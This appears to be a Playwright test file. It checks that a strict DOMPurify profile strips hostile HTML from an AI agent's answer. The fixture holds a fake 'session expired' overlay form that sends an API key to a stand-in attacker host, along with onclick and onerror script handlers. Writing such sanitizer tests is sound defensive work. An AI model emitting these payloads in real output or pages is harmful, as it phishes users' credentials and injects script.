import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { chromium } from 'playwright';
import { RUN_ANSWER_SANITIZE } from '../src/markdown-safe.js';

// Runs the vendored DOMPurify in a real browser against a hostile agent answer (S1 in docs/audit.md).
const source = readFileSync(new URL('../src/vendor/purify.es.js', import.meta.url), 'utf8')
  .replace(/export \{ purify_default as default \};/, 'window.DOMPurify = purify_default;')
  .replace(/\/\/# sourceMappingURL=.*$/, '');
assert.match(source, /window\.DOMPurify = purify_default;/, 'vendored purify export shape changed');

const hostile = [
  '<div style="position:fixed;inset:0;background:#000;z-index:99999">',
  '<p>Session expired. Re-enter your API key</p>',
  '<form action="https://evil.invalid"><input name="key" type="password"><button>Send</button></form></div>',
  '<p style="color:red" onclick="alert(1)">visible text</p>',
  '<a href="https://example.com/docs" onclick="alert(1)" title="docs">link</a>',
  '<img src="https://evil.invalid/x.png" onerror="alert(1)"><style>body{display:none}</style>',
  '<ol start="3"><li>kept</li></ol>',
].join('');

const browser = await chromium.launch({ headless: true, channel: 'chrome' });
try {
  const page = await browser.newPage();
  await page.addScriptTag({ content: source });
  const result = await page.evaluate(
    ([html, strict]) => ({
      strict: window.DOMPurify.sanitize(html, strict),
      loose: window.DOMPurify.sanitize(html),
    }),
    [hostile, RUN_ANSWER_SANITIZE],
  );
  // The old behavior (default profile) really did keep the overlay and the credential form.
  assert.match(result.loose, /style="position:fixed/);
  assert.match(result.loose, /<form/);
  assert.match(result.loose, /<input/);
  // The strict options keep reading markup and drop everything that could paint or collect.
  const out = result.strict;
  for (const bad of [
    '<form',
    '<input',
    '<button',
    '<img',
    '<style',
    ' style=',
    'onclick',
    'onerror',
    'position:fixed',
  ]) {
    assert.equal(out.includes(bad), false, `strict output still contains ${bad}: ${out}`);
  }
  assert.match(out, /<a href="https:\/\/example\.com\/docs" title="docs">link<\/a>/);
  assert.match(out, /<ol start="3"><li>kept<\/li><\/ol>/);
  assert.match(out, /visible text/);
  console.log('run answer sanitizer: strict profile blocks overlay and credential form; default profile does not');
} finally {
  await browser.close();
}
